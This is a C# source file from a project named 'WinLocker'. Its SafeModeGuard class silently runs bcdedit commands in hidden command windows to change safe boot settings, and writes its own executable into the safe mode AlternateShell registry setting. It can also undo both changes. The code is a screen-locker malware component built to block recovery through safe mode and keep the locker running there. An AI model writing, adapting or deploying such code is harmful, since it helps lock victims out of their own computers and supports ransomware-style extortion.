using Microsoft.Win32;
using System.Diagnostics;

namespace WinLocker;

static class SafeModeGuard
{
    const string BootKey   = @"SYSTEM\CurrentControlSet\Control\SafeBoot";
    const string AltShell  = @"SYSTEM\CurrentControlSet\Control\SafeBoot\AlternateShell";

    public static void Disable()
    {
        // 1. bcdedit: safe boot stripped from every entry
        Run("bcdedit /set {current} safeboot none");
        Run("bcdedit /deletevalue {current} safeboot");

        // 2. safe mode alternate shell redirected to our exe
        string exe = Process.GetCurrentProcess().MainModule.FileName;
        using var k = Registry.LocalMachine.CreateSubKey(AltShell, true);
        k?.SetValue("Shell", exe);
    }

    public static void Restore()
    {
        Run("bcdedit /deletevalue {current} safeboot");
        using var k = Registry.LocalMachine.OpenSubKey(AltShell, true);
        k?.DeleteValue("Shell", false);
    }

    static void Run(string cmd)
    {
        var psi = new ProcessStartInfo("cmd.exe", "/c " + cmd)
        {
            CreateNoWindow = true,
            UseShellExecute = false,
            RedirectStandardOutput = true,
            RedirectStandardError  = true
        };
        try { Process.Start(psi)?.WaitForExit(4000); } catch { }
    }
}
